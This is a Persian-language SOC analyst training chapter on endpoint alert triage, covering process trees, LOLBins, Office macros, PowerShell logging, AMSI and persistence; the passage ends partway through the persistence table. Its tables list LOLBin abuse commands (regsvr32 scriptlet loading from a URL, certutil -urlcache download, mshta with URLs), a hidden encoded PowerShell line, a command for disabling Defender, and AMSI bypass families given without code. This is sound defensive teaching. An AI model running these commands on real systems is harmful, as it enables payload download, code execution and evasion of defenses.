# L1-07 : Endpoint alerts

> جست‌وجوی وب در نوشتن این فصل انجام شد (12 دسامبر 2026). فهرست منابع در بخش 10.3 است و موارد نامطمئن در بخش 10.4.
> نسخه‌ها در این فصل : Windows 11 24H2 (build 26100) روی WS01 و WS02، Windows Server 2022 (build 20348) روی DC01، Sysmon 15.21 با schema 4.91 و config ‏sysmon-modular (همان BASE-01 و L1-03)، Windows PowerShell 5.1 و PowerShell 7 (اختیاری)، Microsoft Defender Antivirus داخلی ویندوز، Wazuh 4.14.11 (rule‌های داخلی از tag ‏v4.14.1 خوانده شد)، Security Onion 2.4.211، MITRE ATT&CK v20.1.
> این فصل به‌صورت اختیاری Microsoft 365 Apps (Word) را روی WS01 فرض می‌کند. این محصول پولی است. جایگزین بدون Office در بخش 3.4 آمده.
> نمونه‌ها ساختگی هستند : همه‌ی event‌ها، alert‌ها، process tree‌ها، خروجی Zeek و خروجی اسکریپت‌ها برای آموزش ساخته شده‌اند و از lab زنده گرفته نشده‌اند. درون هر پرونده با هم سازگارند.
> ‏IP‌ها و دامنه‌های «اینترنتی» سناریو از محدوده‌های مستندسازی‌اند (RFC 5737 و دامنه‌ی `.example`)، مثل L1-06.
> اسکریپت‌ها و rule‌ها در محیط نوشتن اجرا نشده‌اند. اولین اجرا در lab خودت تست واقعی آن‌هاست. قبل از هر اجرا متن فایل را بخوان.
> زمان‌ها به UTC. ساعت ویندوزهای lab هم UTC است (L1-03). وقت تهران UTC+03:30 است، بدون DST.
> تاریخ‌ها : ‏SOC in Action پنجشنبه 17 دسامبر 2026. سناریو (ticket ‏T-1070) جمعه 18 دسامبر 2026. یعنی بعد از T-1060 در L1-06.
> پیش‌نیاز : BASE-01 (process، service، task، registry، WMI، Sysmon، audit policy و script block logging)، L1-01 (triage، ticket، ماتریس severity)، L1-02 (rule ‏Wazuh و shadowing)، L1-03 (lab، canary، Sysmon با GPO، snapshot)، L1-04 (phishing، MotW، message tracking روی EX01)، L1-05 (کانال Defender در agent و pivot در Security Onion)، L1-06 (enrichment و نسخه‌ی ATT&CK).
> این فصل نصب lab را توضیح نمی‌دهد. lab همان L1-03 است، با افزوده‌های L1-04 و L1-05.
> فایل‌های همراه در پوشه‌ی `L1-07/` :
> `L1-07-wazuh-rules.xml`، `L1-07-sigma-rules.yml`، `L1-07-wazuh-agent-windows-additions.xml`، `L1-07-New-PowerShellLoggingGpo.ps1`، `L1-07-Invoke-EndpointSim.ps1`، `L1-07-benign-macro.bas`، `L1-07-Get-ProcessTree.ps1`، `L1-07-Get-ScriptBlock.ps1`، `L1-07-Get-PersistenceSnapshot.ps1`، `L1-07-decode-ps.py`، `L1-07-Set-HostIsolation.ps1`، `L1-07-endpoint-triage-checklist.md`.

## 1. هدف فصل

بیشتر alert‌هایی که یک Tier 1 در روز می‌بیند، از endpoint می‌آیند.
یک process عجیب، یک PowerShell با command رمزشده، یک registry value تازه، یک task که کسی یادش نیست.
در این فصل یاد می‌گیری یک process tree را بخوانی و بفهمی کدام parent و child با هم عادی‌اند و کدام نه.
یاد می‌گیری LOLBin‌ها را بشناسی، PowerShell را با سه لایه‌ی logging ببینی، AMSI را بفهمی، و چهار راه رایج persistence را از telemetry پیدا کنی.
هر تکنیک را در lab با ابزار داخلی ویندوز شبیه‌سازی می‌کنی و telemetry واقعی‌اش را در Sysmon، Security، PowerShell و Defender می‌خوانی.
در آخر یک alert واقعی‌نما را triage می‌کنی : Word که PowerShell رمزشده اجرا کرده است.
در کار واقعی این همان چیزی است که در ticket‌های «suspicious process» و «malicious macro» و در هر EDR console می‌بینی.

## 2. مفاهیم

### 2.1 از یک مثال شروع کنیم : Word که PowerShell می‌سازد

صبح جمعه، این alert در صف است :

```text
rule 101701  level 14  WS01
L1-07: Office application spawned PowerShell/shell with encoded or hidden command
ParentImage : C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE
Image       : C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine : powershell.exe -nop -w hidden -enc JABuAD0AJwBPAG4AZQBEAHIAaQB2AGUAIABTAHkAbgBjACAASABlAGEAbAB0AGgA...
```

یک junior دو واکنش رایج دارد.
اول : «Defender چند ثانیه بعد چیزی را block کرده. پس تمام است.»
دوم : روی رشته‌ی base64 گیر می‌کند و وقت را صرف decode دستی آن در یک سایت آنلاین می‌کند.

یک senior به‌ترتیب این‌ها را می‌پرسد :

- این process tree چه می‌گوید؟ Word از کجا باز شد و چه فایلی را باز کرد؟
- این PowerShell دقیقاً چه کرد؟ جوابش در 4104 است، نه در base64.
- ‏Defender کدام مرحله را block کرد؟ قبل از آن مرحله چه اتفاقی افتاده بود؟
- آیا چیزی ماندگار شد؟ persistence کی دوباره اجرا می‌شود؟

این فصل همین چهار سؤال است.
جواب کامل این alert در بخش 4 می‌آید.

### 2.2 process tree

هر process یک parent دارد : process ای که آن را ساخته.
زنجیره‌ی parent و child، process tree است.
‏process tree مهم‌ترین ابزار تو برای فهم یک alert endpoint است، چون «چه چیزی» را به «چرا» وصل می‌کند.
‏`powershell.exe` به‌تنهایی هیچ چیز نمی‌گوید. ‏`WINWORD.EXE → powershell.exe` یک داستان است.

#### field‌هایی که درخت را می‌سازند

‏Sysmon event 1 (ProcessCreate) هم process را دارد و هم parent را :

| ‏field | معنی | نکته‌ی triage |
|---|---|---|
| ‏`ProcessGuid` | شناسه‌ی یکتای process که Sysmon می‌سازد | کلید pivot به همه‌ی event‌های همین process (3، 11، 13، 22). در طول عمر سیستم تکرار نمی‌شود |
| ‏`ProcessId` | ‏PID ویندوز | ویندوز PID را دوباره استفاده می‌کند. برای ساختن درخت در بازه‌ی طولانی به آن اعتماد نکن |
| ‏`Image` | مسیر کامل فایل اجرایی | اول مسیر را ببین، بعد نام را |
| ‏`OriginalFileName` | نام داخل PE header | اگر فایل rename شده باشد، این عوض نمی‌شود (BASE-01، L1-02) |
| ‏`CommandLine` | خط فرمان کامل | بیشترین داده و بیشترین داده‌ی حساس |
| ‏`User`، `IntegrityLevel`، `LogonId` | چه کسی، با چه سطحی، در کدام logon session | ‏Medium یعنی کاربر عادی بدون elevation. ‏`LogonId` تو را به 4624 همان session می‌برد |
| ‏`ParentProcessGuid`، `ParentImage`، `ParentCommandLine`، `ParentUser` | ‏parent | ‏`ParentUser` در نسخه‌های قدیمی Sysmon نبود و در نسخه‌های 13.x اضافه شد؛ شماره‌ی دقیق نسخه را چک نکردم (بخش 10.4). در 15.21 هست |
| ‏`Hashes` | ‏hash فایل | فقط برای lookup طبق قواعد L1-06 |
| ‏`CurrentDirectory` | پوشه‌ی جاری process | یک سرنخ فرعی؛ مثلاً پوشه‌ی temp یک archive |

‏Security 4688 همین داده را با نام‌های دیگر دارد (جدول BASE-01 بخش 3.7). یک فرق مهم : 4688 ‏GUID ندارد و `ParentProcessName` فقط از Windows 10 به بعد هست.

#### parent‌هایی که باید بشناسی

بعضی process‌ها را کاربر مستقیم اجرا نمی‌کند. سیستم از طرف چیز دیگری اجرا می‌کند.
اگر این‌ها را نشناسی، parent را اشتباه می‌خوانی :

| وقتی این اجرا می‌شود | ‏parent در Sysmon 1 | توضیح |
|---|---|---|
| برنامه‌ای که کاربر double-click کرد | ‏`explorer.exe` | حالت عادی دسکتاپ |
| ‏action یک scheduled task | ‏`svchost.exe -k netsvcs -p -s Schedule` | ‏parent، سرویس Task Scheduler است، نه کسی که task را ساخت (L1-05) |
| ‏consumer یک WMI subscription از نوع CommandLine | ‏`WmiPrvSE.exe` | ‏ActiveScript consumer در `scrcons.exe` اجرا می‌شود |
| یک service | ‏`services.exe` | خود binary سرویس |
| ‏Run key در logon | ‏`explorer.exe` | ‏Run key‌های HKCU و HKLM را explorer هنگام logon اجرا می‌کند. برای همین parent یک Run key مشکوک «عادی» به نظر می‌رسد |
| ‏macro در Office | خود Office، مثلاً `WINWORD.EXE` | اگر macro از راه WMI یا COM اجرا کند، parent عوض می‌شود (پایین‌تر) |

#### درخت عادی و درخت مشکوک

```mermaid
flowchart LR
  subgraph N["عادی"]
    E1["explorer.exe"] --> W1["WINWORD.EXE"]
    W1 --> S1["splwow64.exe<br/>چاپ"]
    E1 --> C1["cmd.exe"] --> P1["ping.exe"]
  end
  subgraph S["مشکوک"]
    E2["explorer.exe"] --> Z2["7zFM.exe"] --> W2["WINWORD.EXE"]
    W2 --> P2["powershell.exe -w hidden -enc ..."]
    P2 -. "Sysmon 3" .-> NET["198.51.100.23:80"]
    SV["svchost.exe -s Schedule"] --> P3["powershell.exe -enc ...<br/>30 دقیقه بعد"]
  end
```

قاعده‌ی کلی : هر چه یک process بیشتر برای «سند» یا «سرویس» ساخته شده باشد، child ‏shell یا interpreter برایش عجیب‌تر است.
‏Word، Excel، Outlook، Adobe Reader، مرورگر، `w3wp.exe` (IIS) و `sqlservr.exe` نباید `powershell.exe`، `cmd.exe` یا `mshta.exe` بسازند.
استثنا همیشه هست : یک add-in قدیمی، یک template اداری، یک ابزار گزارش. استثنا را با داده‌ی خود مشتری ثابت کن، نه با حدس.

#### سه دام در خواندن درخت

دام 1 : parent spoofing.
یک process می‌تواند موقع ساختن child، process دیگری را به‌عنوان parent معرفی کند (ویژگی `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` در CreateProcess).
در این حالت Sysmon و 4688 همان parent جعلی را می‌نویسند.
تشخیص مطمئن آن به telemetry سطح kernel مثل ETW provider ‏`Microsoft-Windows-Kernel-Process` نیاز دارد که EDR‌ها دارند و Sysmon ندارد.
نشانه‌ی ساده در Sysmon : parent ای که منطقاً نباید این child را بسازد، مثل `explorer.exe` که `rundll32.exe` با DLL از Temp می‌سازد، در حالی که کاربر logon نکرده.
این‌که 4688 در حالت spoofing کدام PID را به‌عنوان Creator می‌نویسد را با اطمینان نمی‌دانم (بخش 10.4).

دام 2 : کار از طرف دیگری.
وقتی PowerShell یک task را با `Register-ScheduledTask` می‌سازد، هیچ `schtasks.exe` ای اجرا نمی‌شود.
فایل task را خود سرویس Task Scheduler می‌نویسد. پس Sysmon 11 برای فایل task به نام `svchost.exe` ثبت می‌شود، نه PowerShell.
همین برای service هم هست : Sysmon 13 روی `ImagePath` را `services.exe` می‌نویسد، نه `sc.exe`.
اگر فقط دنبال «چه process ای این registry را نوشت» باشی، مهاجم را گم می‌کنی.

دام 3 : process عمرش تمام شده.
بیشتر process‌های مخرب چند ثانیه زنده‌اند.
در live response، `Get-Process` آن‌ها را نشان نمی‌دهد. درخت را از log می‌سازی، نه از حافظه‌ی فعلی.

### 2.3 LOLBin‌ها

‏LOLBin یعنی Living Off the Land Binary : یک فایل اجرایی امضاشده و داخلی ویندوز که مهاجم برای کار خودش از آن استفاده می‌کند.
چرا مهاجم این کار را می‌کند؟
- فایل از قبل روی سیستم هست. لازم نیست چیزی بیاورد.
- امضای Microsoft دارد. application control ساده و بعضی آنتی‌ویروس‌ها به آن اعتماد می‌کنند.
- در log شبیه کار عادی admin است.

پروژه‌ی LOLBAS ‏(lolbas-project.github.io) فهرست عمومی این فایل‌ها و کاربردهای مخربشان است. برای مدافع یک مرجع تشخیص است.
در ATT&CK v20.1 بیشترشان زیر T1218 ‏(System Binary Proxy Execution) در tactic ‏Stealth ‏(TA0005) هستند.
‏v19 tactic قدیمی Defense Evasion را دو تکه کرد : Stealth همان ID ‏TA0005 را نگه داشت و Defense Impairment ‏(TA0112) تازه است (L1-06).

چهار LOLBin این فصل :

| ‏binary | کار عادی | سوءاستفاده‌ی رایج | ‏ATT&CK v20.1 | نشانه در telemetry | چقدر پرسروصدا |
|---|---|---|---|---|---|
| ‏`rundll32.exe` | اجرای یک تابع export‌شده از یک DLL. ‏Control Panel و خیلی از نصب‌کننده‌ها | اجرای DLL مهاجم از Temp یا AppData، اجرای JavaScript با `mshtml,RunHTMLApplication`، ‏proxy با `ShellExec_RunDLL` | ‏T1218.011 | ‏DLL در مسیر user-writable، `javascript:`، rundll32 بدون آرگومان، rundll32 با اتصال شبکه | خیلی زیاد. فقط با شرط مسیر یا آرگومان |
| ‏`regsvr32.exe` | ثبت COM DLL | ‏`/s /n /u /i:<url یا فایل .sct> scrobj.dll` : اجرای scriptlet، حتی از URL ‏("Squiblydoo") | ‏T1218.010 | ‏`/i:` همراه `scrobj.dll`، URL در command line، Sysmon 3 از regsvr32، child ‏cmd یا PowerShell | کم. ‏regsvr32 با scrobj در کار عادی تقریباً نیست |
| ‏`mshta.exe` | اجرای فایل HTA (برنامه‌ی HTML) | ‏`mshta http://...`، ‏`mshta vbscript:...`، ‏`mshta javascript:...` | ‏T1218.005 | ‏inline script، URL، parent ‏Office یا مرورگر | کم. ابزارهای قدیمی HTA را inventory کن |
| ‏`certutil.exe` | مدیریت certificate | ‏`-urlcache -split -f <url>` برای دانلود، `-decode` برای باز کردن payload ‏base64 | ‏T1105 و T1140 | ‏`-urlcache` یا `-verifyctl` با URL، `-decode` روی فایل غیر certificate، Sysmon 3 از certutil | متوسط. تیم PKI از `-decode` و `-dump` استفاده می‌کند |

‏LOLBin‌های دیگری که باید اسمشان را بشناسی : `bitsadmin.exe` (دانلود، T1197)، `msbuild.exe` و `installutil.exe` (اجرای کد .NET، T1127 و T1218.004)، `wmic.exe` (اجرا و lateral movement)، `cmstp.exe` (T1218.003)، `forfiles.exe` و `hh.exe`.
وضعیت `wmic.exe` طبق KB5067470 مایکروسافت : در Windows 11 ‏23H2 و 24H2 به‌صورت پیش‌فرض غیرفعال بود و به‌صورت Feature on Demand نصب می‌شد، در ارتقا به 25H2 حذف شد، و از به‌روزرسانی preview اوت 2026 برای 24H2 و 25H2 کامل حذف شده و دیگر FoD هم نیست.
روی WS01 و WS02 با `Get-WindowsCapability -Online -Name WMIC*` چک کن. روی Windows Server 2022 ‏(DC01) و ویندوزهای قدیمی‌تر مشتری هنوز هست.
‏WMI خودش حذف نشده. مهاجم همان کار را با `Invoke-CimMethod` در PowerShell می‌کند، که در 4103 دیده می‌شود، نه در Sysmon 1.

اصل تشخیص LOLBin : نام binary را alert نکن.
‏`rundll32.exe` در یک روز عادی هزاران بار اجرا می‌شود.
روی سه چیز alert کن :
- آرگومان : `javascript:`، `/i:`، `-urlcache`، URL.
- مسیر چیزی که load یا اجرا می‌کند : Temp، AppData، `C:\Users\Public`، `C:\ProgramData`.
- رابطه : parent غیرعادی (Office، مرورگر) یا child غیرعادی (shell، interpreter) یا اتصال شبکه.

و همیشه `OriginalFileName` را کنار `Image` بخوان.
مهاجمی که `certutil.exe` را به `update.exe` تغییر نام بدهد، از rule ای که فقط `Image` را می‌بیند رد می‌شود. ‏Wazuh rule داخلی 92016 دقیقاً همین را برای certutil می‌گیرد.

### 2.4 Office و child process

‏macro کد VBA داخل یک سند Office است (`.docm`، `.xlsm`، یا `.doc` قدیمی).
‏macro می‌تواند با `Shell` یا `CreateObject("WScript.Shell")` هر برنامه‌ای را اجرا کند.
نتیجه در telemetry : `WINWORD.EXE` یا `EXCEL.EXE` به‌عنوان parent یک shell یا interpreter. ‏ATT&CK : T1204.002 برای اجرای فایل توسط کاربر، T1059.005 برای VBA، و T1566.001 اگر از email آمده باشد.

‏L1-04 بخش 2.7 گفت چرا macro کمتر شده :
از 2022 به بعد، Office اجرای macro را در فایلی که Mark of the Web ‏(MotW) دارد به‌صورت پیش‌فرض block می‌کند.
ولی «کمتر» یعنی «صفر» نیست. سه راه رایج که macro هنوز به کاربر می‌رسد :

| راه | چرا macro block نمی‌شود |
|---|---|
| فایل داخل یک archive، باز شده با ابزاری که MotW را منتقل نمی‌کند | فایل استخراج‌شده Zone.Identifier ندارد. ابزار داخلی ویندوز برای ZIP آن را منتقل می‌کند. ‏7-Zip از 22.00 این قابلیت را دارد ولی پیش‌فرض خاموش است؛ ابزارهای دیگر را در نسخه‌ی خودشان چک کن |
| فایل داخل ISO یا VHD (L1-04) | فایل‌سیستم داخل image ‏MotW نمی‌گیرد. مایکروسافت بعداً انتقال MotW به ISO را اضافه کرد؛ رفتار به build وابسته است |
| فایل از share داخلی، از USB، یا از یک Trusted Location | این مسیرها اصلاً MotW ندارند. کاربر فقط نوار زرد «Enable Content» را می‌بیند |

در lab، فایلی که خودت روی WS01 ساخته‌ای MotW ندارد. برای همین تست بخش 3.4 کار می‌کند.

‏child‌های عادی Office را بشناس تا هر alert را TP نخوانی :
- ‏`splwow64.exe` : چاپ از برنامه‌ی 64 بیتی.
- مرورگر (`msedge.exe`، `chrome.exe`) : کلیک کاربر روی لینک در سند یا email.
- ‏`OfficeClickToRun.exe`، `msoia.exe`، `ai.exe` : به‌روزرسانی و telemetry خود Office. نام‌ها بین نسخه‌ها فرق دارند؛ در داده‌ی خودت ببین.
- ‏`cmd.exe` یا PowerShell از یک add-in شناخته‌شده‌ی سازمان : این BTP است، با مدرک.

#### ASR : جلوگیری، نه فقط تشخیص

‏Microsoft Defender یک مجموعه rule به نام Attack Surface Reduction ‏(ASR) دارد.
مهم‌ترین آن برای این فصل :

| ‏rule | ‏GUID | ‏event در `Microsoft-Windows-Windows Defender/Operational` |
|---|---|---|
| ‏Block all Office applications from creating child processes | `d4f940ab-401b-4efc-aadc-ad5f3c50688a` | ‏1121 در حالت Block، 1122 در حالت Audit، 1129 وقتی کاربر در حالت Warn از block رد شود |

دو rule مرتبط دیگر که در عمل کنارش فعال می‌شوند : «Block Win32 API calls from Office macros» ‏(`92e97fa1-2edf-4476-bdd6-9dd0b4dddc7b`) و «Block Office applications from creating executable content» ‏(`3b576869-a4ec-4529-8536-b80a7769e899`).
این دو GUID را از حافظه نوشته‌ام و فقط اولی را در منبع رسمی چک کردم (بخش 10.4).

‏ASR با Defender Antivirus روی Windows 10 و 11 کار می‌کند. گزارش متمرکز و مدیریت راحتش به Microsoft Defender for Endpoint نیاز دارد که پولی و cloud است.
در lab، rule را در حالت Audit با GPO این فصل روشن می‌کنی و event ‏1122 را در Wazuh می‌بینی.
قاعده‌ی میدانی : ASR را اول در Audit بگذار، دو تا چهار هفته event‌ها را جمع کن، استثناها را ثبت کن، بعد Block.

### 2.5 PowerShell logging

‏PowerShell محبوب‌ترین ابزار مهاجم روی ویندوز است، چون همه جا هست و مستقیم به .NET و Win32 API دسترسی دارد.
خبر خوب : PowerShell بهترین logging را بین interpreter‌های ویندوز دارد. ‏ATT&CK : T1059.001.

#### لایه‌های logging

| منبع | ‏event | کجا | چه چیزی ثبت می‌شود | فعال‌سازی | در lab |
|---|---|---|---|---|---|
| ‏script block logging | ‏4104 | ‏`Microsoft-Windows-PowerShell/Operational` | متن هر script block، بعد از decode شدن `-EncodedCommand` و کد ساخته‌شده با `Invoke-Expression` | ‏policy ‏`EnableScriptBlockLogging` | روشن از BASE-01 (GPO ‏`BASE01-Audit-Baseline`) |
| ‏module logging | ‏4103 | همان channel | هر cmdlet و function اجراشده با پارامترها و مقدارشان (`Payload`) | ‏`EnableModuleLogging` و فهرست `ModuleNames` | این فصل روشن می‌کند |
| ‏engine lifecycle | ‏400، 403 | ‏log کلاسیک `Windows PowerShell` | شروع و پایان engine با `HostApplication` (کل command line) و `EngineVersion` | همیشه روشن | این فصل جمع‌آوری می‌کند |
| ‏pipeline execution | ‏800 | ‏`Windows PowerShell` | شبیه 4103، با module logging | همراه module logging | جمع‌آوری نمی‌شود، تکراری و پرحجم |
| ‏transcription | فایل متنی | پوشه‌ی `OutputDirectory` | ورودی و خروجی session، مثل یک ضبط‌کننده‌ی صفحه | ‏`EnableTranscripting` | این فصل روشن می‌کند |
| ‏invocation logging | ‏4105، 4106 | ‏Operational | شروع و پایان هر script block | ‏`EnableScriptBlockInvocationLogging` | خاموش. حجم زیاد، ارزش کم |

یک نکته‌ی 4104 که خیلی‌ها نمی‌دانند : حتی وقتی script block logging با policy روشن نیست، PowerShell 5 به بعد block‌هایی را که با فهرست داخلی کلمه‌های مشکوکش match شوند، با سطح Warning در 4104 ثبت می‌کند.
این رفتار را از یک منبع vendor ‏(CrowdStrike، 2016) تأیید کردم، نه از صفحه‌ی فعلی Microsoft. فهرست کلمه‌ها هم مستند عمومی نیست (بخش 10.4).
یعنی 4104 با Level ‏Warning یک اشاره است، نه یک log کامل.

#### PowerShell 7 جداست

‏`pwsh.exe` (PowerShell 7) policy و channel خودش را دارد :
- ‏policy زیر `HKLM\SOFTWARE\Policies\Microsoft\PowerShellCore`، نه `...\Windows\PowerShell`.
- ‏event‌ها در channel ‏`PowerShellCore/Operational`.
- این channel فقط بعد از ثبت manifest وجود دارد. نصب‌کننده‌ی MSI این کار را می‌کند. برای نسخه‌ی zip باید `RegisterManifest.ps1` از `$PSHOME` را اجرا کنی.

اگر فقط policy‌های Windows PowerShell را تنظیم کنی و مهاجم `pwsh.exe` را بیاورد یا از قبل نصب باشد، 4104 نداری.
‏GPO این فصل هر دو را تنظیم می‌کند و agent.conf هر دو channel را می‌خواند.

#### PowerShell 2.0 و downgrade

‏engine نسخه‌ی 2.0 نه AMSI دارد، نه script block logging.
مهاجم با `powershell.exe -Version 2` می‌توانست هر دو را دور بزند. ‏ATT&CK v20.1 : T1685 ‏(Disable or Modify Tools)، که از v19 جای T1562.001 و T1562.010 قدیمی را گرفته.
وضعیت 2026 :
- ‏Windows 11 24H2 از اوت 2025 دیگر PowerShell 2.0 ندارد. ‏`-Version 2` حالا engine ‏5.1 را بالا می‌آورد (KB5065506).
- ‏Windows Server 2025 از سپتامبر 2025 هم همین‌طور.
- ‏Windows Server 2022، یعنی DC01، هنوز می‌تواند feature ‏`MicrosoftWindowsPowerShellV2` را داشته باشد. چک کن : `Get-WindowsFeature PowerShell-V2` روی DC01.
تشخیص : event ‏400 در log کلاسیک با `EngineVersion=2.` (rule ‏101734).

#### anatomy یک encoded command

```text
powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...
```

- ‏`-nop` : `-NoProfile`.
- ‏`-w hidden` : `-WindowStyle Hidden`. کاربر پنجره‌ای نمی‌بیند.
- ‏`-enc` : کوتاه‌شده‌ی `-EncodedCommand`. PowerShell هر پیشوند یکتای یک پارامتر را قبول می‌کند : `-e`، `-ec`، `-en`، `-enc`، `-enco` و بقیه. ‏`/` هم به‌جای `-` قبول است.
- رشته : base64 ِ متن **UTF-16LE**. برای همین decode با UTF-8 متن پر از `\0` می‌دهد.

الگوهایی که با چشم می‌شناسی :
- ‏UTF-16LE یعنی بعد از هر کاراکتر ASCII یک بایت صفر. در base64 این به حرف‌های `A` زیاد تبدیل می‌شود : `...AGUAIAB...`.
- ‏`JAB` در ابتدا یعنی متن با `$` شروع می‌شود (یک متغیر).
- ‏`SQBFAFgA` یعنی `IEX`. ‏`aQBlAHgA` یعنی `iex`.
- ‏`SUVY` (بدون A‌های میانی) یعنی همان `IEX` ولی با UTF-8؛ احتمالاً یک لایه‌ی `FromBase64String` داخلی است، نه `-EncodedCommand`.

‏`-EncodedCommand` خودش مخرب نیست. بعضی ابزارهای مدیریتی برای فرار از مشکل quote همین کار را می‌کنند.
ولی با parent ‏Office، با `-w hidden`، یا با اتصال شبکه‌ی بعدش، تقریباً همیشه TP است.

‏decode را کجا انجام بده؟
- بهترین : اصلاً decode نکن، 4104 همان لحظه را بخوان. متن decode‌شده آن‌جاست.
- اگر 4104 نداری : `L1-07-decode-ps.py` روی SRV-LNX01. کاملاً static است و چیزی اجرا نمی‌کند.
- هرگز : رشته را در یک سایت آنلاین decode نکن. command می‌تواند داده‌ی مشتری، نام سرور یا credential داشته باشد. هرگز هم آن را با `powershell -enc` «امتحان» نکن.

#### داده‌ی حساس

‏4103، 4104 و transcript هر چیزی را که در PowerShell تایپ یا اجرا شده ثبت می‌کنند : password‌هایی که admin در یک اسکریپت نوشته، connection string، token.
قبل از روشن کردن نزد مشتری به او بگو. دسترسی خواندن این channel و پوشه‌ی transcript را محدود کن.
در ticket کل script block را نگذار. ‏hash و یک تکه‌ی کوتاه کافی است.
‏Windows امکان Protected Event Logging را هم دارد : متن 4104 با یک certificate رمز می‌شود و فقط دارنده‌ی کلید خصوصی (SIEM یا collector) آن را می‌خواند. پیاده‌سازی‌اش در این فصل نیست (بخش 10).

### 2.6 AMSI

‏AMSI یعنی Antimalware Scan Interface.
یک API در ویندوز که به برنامه‌ها اجازه می‌دهد محتوا را قبل از اجرا به آنتی‌ویروس نصب‌شده بدهند تا scan شود.
نکته‌ی کلیدی : AMSI محتوا را **بعد از** de-obfuscation می‌بیند.
اسکریپتی که روی دیسک رمز و تکه‌تکه است، در لحظه‌ی اجرا باید به متن واضح تبدیل شود. ‏PowerShell همان متن را به AMSI می‌دهد.

```mermaid
flowchart LR
  A["اسکریپت رمزشده<br/>-enc یا FromBase64String"] --> B["PowerShell engine<br/>decode و compile"]
  B --> C["AmsiScanBuffer<br/>متن واضح هر script block"]
  C --> D["AMSI provider<br/>Microsoft Defender"]
  D -->|"تمیز"| E["اجرا"]
  D -->|"مخرب"| F["block<br/>ScriptContainedMaliciousContent"]
  F --> G["Defender 1116<br/>Detection Source: AMSI"]
  B --> H["4104<br/>script block logging"]
```

اجزای ویندوز که از AMSI استفاده می‌کنند، طبق مستند Microsoft : UAC، PowerShell، Windows Script Host (`wscript.exe` و `cscript.exe`)، JavaScript و VBScript، و macro‌های VBA در Office.
منابع vendor و community موارد دیگری هم گزارش کرده‌اند، مثل بارگذاری assembly در .NET Framework 4.8 و macro‌های Excel 4.0 ‏(XLM). این‌ها را از مستند اصلی چک نکردم (بخش 10.4).

#### AMSI چه telemetry ای می‌دهد

- خود AMSI به‌صورت پیش‌فرض هیچ event log ای نمی‌نویسد.
- وقتی Defender چیزی را از AMSI تشخیص بدهد : event ‏1116 در `Microsoft-Windows-Windows Defender/Operational` با `Detection Source: AMSI` و `Process Name` همان interpreter. بعد 1117 برای action.
- ‏ETW provider ‏`Microsoft-Antimalware-Scan-Interface` همه‌ی scan‌ها را دارد، ولی به‌صورت پیش‌فرض جایی ذخیره نمی‌شود. EDR‌ها از آن استفاده می‌کنند. در lab با `logman` می‌شود trace گرفت؛ در این فصل لازم نیست.

#### تست امن AMSI

‏Microsoft یک رشته‌ی تست رسمی دارد، شبیه EICAR برای فایل :

```text
AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386
```

اگر این رشته در یک script block اجرا شود، Defender آن را با نام `Virus:Win32/MpTest!amsi` تشخیص می‌دهد و block می‌کند.
این رشته هیچ کاری نمی‌کند. فقط زنجیره‌ی PowerShell ← AMSI ← Defender ← event log ← Wazuh را ثابت می‌کند. مثل canary ‏L1-03، ولی برای AMSI.

#### AMSI bypass از نگاه مدافع

مهاجم می‌داند AMSI او را می‌بیند. برای همین اولین خط خیلی از اسکریپت‌های مخرب تلاش برای خاموش کردن AMSI در همان process است. ‏ATT&CK v20.1 : T1685.
خانواده‌های رایج، فقط برای تشخیص :

| خانواده | ایده | ردی که می‌ماند | تشخیص |
|---|---|---|---|
| ‏reflection روی کلاس داخلی | با reflection یک field داخلی کلاس `AmsiUtils` را طوری تغییر می‌دهد که PowerShell فکر کند AMSI راه نیفتاده | ‏4104 با رشته‌هایی مثل `AmsiUtils` و `amsiInitFailed`، معمولاً تکه‌تکه | ‏rule ‏101731 و Sigma همین فصل. خود Defender هم امضاهای زیادی برای این‌ها دارد |
| ‏patch حافظه | بایت‌های تابع `AmsiScanBuffer` در `amsi.dll` داخل همان process عوض می‌شود | ‏4104 با `AmsiScanBuffer`، `VirtualProtect`، `GetProcAddress` | ‏rule ‏101731. ‏EDR‌ها تغییر حافظه را مستقیم می‌بینند |
| ‏downgrade | اجرا با PowerShell 2.0 | ‏400 با `EngineVersion=2.` | ‏rule ‏101734 |
| تغییر provider | حذف یا دست‌کاری کلید provider ‏AMSI در registry (`HKLM\SOFTWARE\Microsoft\AMSI\Providers`) | ‏Sysmon 12 و 13 روی همان کلید، نیاز به admin | ‏rule ‏Sysmon روی آن کلید (افزوده‌ی بخش 10) |
| غیرفعال کردن Defender | ‏`Set-MpPreference -DisableRealtimeMonitoring` یا exclusion | ‏4103، 4104، Defender 5001 و 5007 | ‏rule ‏101733 و L1-05. ‏Tamper Protection جلوی خیلی از این‌ها را می‌گیرد |

آنچه حذف شد : کد کامل هیچ bypass ای در این فصل نیست، و در نمونه‌های 4104 فقط تکه‌ی اول خط نشان داده می‌شود. دلیل : مدافع برای تشخیص به رشته‌ها و ردها نیاز دارد، نه به کد کاری.

دو نکته‌ی مهم :
- اگر bypass موفق شود، AMSI دیگر چیزی گزارش نمی‌کند. ولی 4104 هنوز متن را ثبت می‌کند، چون script block logging مستقل از AMSI است.
- برعکس، اگر Defender تشخیص AMSI داد، یعنی کد واقعاً به مرحله‌ی اجرا رسیده بود. «block شد» یعنی همان script block block شد، نه این‌که هیچ چیزی اجرا نشد.

### 2.7 persistence رایج

‏persistence یعنی مهاجم بعد از reboot یا logoff هم برگردد.
چهار روش رایج در ویندوز، همه زیر tactic ‏Persistence ‏(TA0003) در ATT&CK v20.1 :

| روش | ‏ATT&CK | کجا ذخیره می‌شود | چه کسی و کی اجرا می‌کند | ‏admin لازم است؟ | ‏telemetry |
|---|---|---|---|---|---|
| ‏Run key | ‏T1547.001 | ‏`HKCU\Software\Microsoft\Windows\CurrentVersion\Run` و `RunOnce`، همین در HKLM و `WOW6432Node`، و پوشه‌ی Startup | ‏`explorer.exe` موقع logon کاربر | برای HKCU نه، برای HKLM بله | ‏Sysmon 13 (با `reg.exe` یک Sysmon 1 هم)، Sysmon 11 برای Startup |
| ‏service | ‏T1543.003 | ‏`HKLM\SYSTEM\CurrentControlSet\Services\<name>` با `ImagePath` | ‏`services.exe` در boot یا با دستور، معمولاً با LocalSystem | بله | ‏System 7045، Security 4697، Sysmon 13 روی `ImagePath` (نوشته‌شده توسط `services.exe`) |
